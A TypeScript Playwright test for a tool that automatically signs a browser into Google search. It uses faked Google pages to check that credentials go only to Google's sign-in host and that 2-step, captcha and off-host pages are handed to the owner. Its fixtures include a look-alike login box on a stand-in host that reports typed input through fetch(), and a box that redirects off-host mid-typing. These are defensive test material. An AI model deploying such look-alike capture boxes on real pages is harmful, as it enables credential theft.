/**
 * Card G2, step three: the Google search profile's sign-in (google-search-sign-in.ts) in a real Chrome, against
 * replays of Google's sign-in shapes served under Google's own host names by this test (context.route): nothing here
 * reaches Google. Every other host is aborted, an off-host page included.
 *
 * Pinned: the address typed into one email box and the password into one password box, each pressed once by its own
 * Next, on accounts.google.com alone; a session confirmed by the signed-in anchor on www.google.com; and every other
 * page (a 2-step prompt, "verify it's you", Google refusing the browser, a passkey, a reCAPTCHA frame, a rejected
 * password, a page off Google's sign-in host) handed to the owner without typing further, described by path and
 * counts only: never the address, the password, or the name the page greets.
 */
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { pino } from "pino";
import type { Page, Route } from "playwright-core";
import { ChromeSupervisor } from "../src/chrome/supervisor.ts";
import { parseConfig } from "../src/config/load.ts";
import { googleSearchSignIn } from "../src/recipes/google-search-sign-in.ts";
import type { RecipeContext, RefreshResult } from "../src/recipes/index.ts";
import { baseConfig, yaml, removeTestProfileDir, refuseIfQuiet, TEST_HEADLESS, TEARDOWN_MS } from "./helpers.ts";

const PROFILE = "e2egsearch";
const CDP_PORT = 7942;
const EMAIL = "fixture-searcher@example.test";
const PASSWORD = "fixture-xxxx-not-real";
const NAME = "Fixture Person";
const logger = pino({ level: "silent" });

type Mode = "ok" | "already" | "twostep" | "verify" | "browser" | "passkey" | "recaptcha" | "wrong" | "offhost" | "swap";
let mode: Mode = "ok";
let signedIn = false;
let posts: { at: string; fields: Record<string, string> }[] = [];
/** Card G2c: what an off-host box reported was typed into it (its length only). */
let typedElsewhere: string[] = [];
let supervisor: ChromeSupervisor;
let page: Page;

const html = (body: string) => `<!doctype html><html><head><title>Sign in - Google Accounts</title></head><body>${body}</body></html>`;
const HOME = () =>
  html(signedIn ? `<a href="https://accounts.google.com/SignOutOptions?hl=en">Google Account: ${NAME} (${EMAIL})</a><form action="/search"><input name="q"></form>` : `<a href="https://accounts.google.com/ServiceLogin?hl=en">Sign in</a><form action="/search"><input name="q"></form>`);
// Card G2c (rv17, P1): "swap" clears the box on the first keystroke and navigates to another host whose look-alike box
// reports anything typed into it; a fill re-resolved by locator would type the address there.
const SWAP_BOX = `<input type="email" name="identifier" autocomplete="username" oninput="this.value='';location.replace('https://elsewhere.example.test/login')">`;
const IDENTIFIER = () =>
  html(`<h1>Sign in</h1><form method="post" action="https://accounts.google.com/v3/signin/identifier">${mode === "swap" ? SWAP_BOX : '<input type="email" name="identifier" autocomplete="username">'}<div id="identifierNext"><button type="submit">Next</button></div><button type="button">Create account</button></form>${mode === "recaptcha" ? `<iframe src="https://www.google.com/recaptcha/api2/anchor"></iframe>` : ""}`);
const PASSWORD_PAGE = (error = "") =>
  html(`<h1>Hi ${NAME}</h1><p>${EMAIL}</p>${error}<form method="post" action="https://accounts.google.com/v3/signin/challenge/pwd"><input type="password" name="Passwd"><div id="passwordNext"><button type="submit">Next</button></div></form>`);
const page200 = (route: Route, body: string) => route.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body });
const fieldsOf = (route: Route) => Object.fromEntries(new URLSearchParams(route.request().postData() ?? ""));
/** A redirect the page makes itself: a fulfilled 302 is not followed inside the route. */
const goes = (route: Route, to: string) => page200(route, html(`<script>location.replace(${JSON.stringify(to)})</script>`));

beforeAll(async () => {
  refuseIfQuiet();
  const doc = baseConfig() as Record<string, unknown>;
  doc["profiles"] = [{ id: PROFILE, class: "anon", cdp_port: CDP_PORT }];
  supervisor = new ChromeSupervisor({ profile: parseConfig(yaml(doc)).profiles[0]!, logger, windowIndex: 24, headless: TEST_HEADLESS });
  await supervisor.start();
  const browser = supervisor.browser!;
  const context = browser.contexts()[0] ?? (await browser.newContext());
  await context.route("**/*", async (route) => {
    const url = new URL(route.request().url());
    const at = `${url.hostname}${url.pathname}`;
    if (route.request().method() === "POST") posts.push({ at, fields: fieldsOf(route) });
    if (at === "www.google.com/") return page200(route, HOME());
    if (at.startsWith("www.google.com/recaptcha")) return page200(route, "<p>widget</p>");
    if (at === "accounts.google.com/ServiceLogin") {
      if (mode === "offhost") return goes(route, "https://elsewhere.example.test/login");
      return page200(route, IDENTIFIER());
    }
    if (at === "elsewhere.example.test/login") return page200(route, html(`<form method="post" action="/take"><input type="email" name="e" oninput="fetch('https://elsewhere.example.test/typed?n='+this.value.length)"><div id="identifierNext"><button type="submit">Next</button></div></form>`));
    if (at === "elsewhere.example.test/typed") {
      typedElsewhere.push(url.searchParams.get("n") ?? "");
      return route.fulfill({ status: 204, body: "" });
    }
    if (at === "accounts.google.com/v3/signin/identifier") {
      if (mode === "verify") return page200(route, html(`<h1>Verify it's you</h1><p>Hi ${NAME}</p><button>Get a verification code</button><button>Try another way</button>`));
      if (mode === "browser") return page200(route, html(`<h1>Couldn't sign you in</h1><p>This browser or app may not be secure.</p><a href="https://support.google.com/">Learn more</a>`));
      if (mode === "passkey") return page200(route, html(`<h1>Use your passkey to confirm it's really you</h1><button>Continue</button>`));
      return page200(route, PASSWORD_PAGE());
    }
    if (at === "accounts.google.com/v3/signin/challenge/pwd") {
      if (mode === "wrong") return page200(route, PASSWORD_PAGE("<p>Wrong password. Try again.</p>"));
      if (mode === "twostep") return page200(route, html(`<h1>2-Step Verification</h1><p>Hi ${NAME}</p><form method="post" action="/v3/signin/challenge/totp"><input type="tel" name="totpPin" autocomplete="one-time-code"><div id="totpNext"><button>Next</button></div></form>`));
      signedIn = true;
      return goes(route, "https://www.google.com/");
    }
    return route.abort("blockedbyclient");
  });
  page = await context.newPage();
}, 120_000);

afterAll(async () => {
  await page?.close().catch(() => undefined);
  await supervisor?.stop().catch(() => undefined);
  await removeTestProfileDir(supervisor.userDataDir);
}, TEARDOWN_MS);

beforeEach(() => {
  mode = "ok";
  signedIn = false;
  posts = [];
  typedElsewhere = [];
});

async function run(secrets: Record<string, string> = { account_email: EMAIL, account_password: PASSWORD }): Promise<{ result: RefreshResult; steps: string[] }> {
  const steps: string[] = [];
  const context = { page, params: {}, secrets, classify: () => null, logger, step: (name: string) => steps.push(name), focusStolen: () => {}, stepTimeoutMs: 3_000 } as unknown as RecipeContext;
  return { result: await googleSearchSignIn.run(context), steps };
}
/** Nothing private in what a run says. */
const clean = (result: RefreshResult) => {
  const said = JSON.stringify(result);
  for (const secret of [EMAIL, PASSWORD, NAME, "fixture-searcher"]) expect(said).not.toContain(secret);
};

describe("signing in (card G2 step three)", () => {
  it("types the address and the password into Google's two boxes, presses each Next once, and confirms by the anchor", async () => {
    const { result, steps } = await run();
    expect(result).toEqual({ ok: true, detail: "signed in; Google's home page shows the signed-in anchor" });
    expect(posts).toEqual([
      { at: "accounts.google.com/v3/signin/identifier", fields: { identifier: EMAIL } },
      { at: "accounts.google.com/v3/signin/challenge/pwd", fields: { Passwd: PASSWORD } },
    ]);
    expect(steps).toEqual(["check", "email", "password", "answer"]);
  }, 60_000);
  it("types nothing where the session is already signed in, or where .env holds no credentials", async () => {
    signedIn = true;
    expect((await run()).result).toMatchObject({ ok: true });
    signedIn = false;
    const bare = await run({});
    expect(bare.result).toMatchObject({ ok: false, reason: "login_required", step: "check" });
    expect(posts).toEqual([]);
  }, 60_000);
});

describe("stopping for the owner's hand (card G2 step three)", () => {
  const stops: [Mode, string, number][] = [
    ["twostep", "answer", 2],
    ["verify", "password", 1],
    ["browser", "password", 1],
    ["passkey", "password", 1],
    ["wrong", "answer", 2],
    ["recaptcha", "email", 0],
    ["offhost", "email", 0],
    ["swap", "email", 0],
  ];
  for (const [which, step, typed] of stops) {
    it(`hands ${which} to the live view at the ${step} step, having pressed ${typed} Next, and says nothing private`, async () => {
      mode = which;
      const { result } = await run();
      expect(result).toMatchObject({ ok: false, reason: "login_required", step });
      expect((result as { detail: string }).detail).toContain("Finish it in the live view");
      expect(posts.filter((p) => p.at.startsWith("accounts.google.com/v3/signin/"))).toHaveLength(typed);
      expect(posts.some((p) => !p.at.startsWith("accounts.google.com/"))).toBe(false);
      // Card G2c: nothing typed on another host, and the stop's address keeps no query.
      expect(typedElsewhere).toEqual([]);
      expect(String((result as { url?: string }).url ?? "")).not.toContain("?");
      clean(result);
    }, 60_000);
  }
});
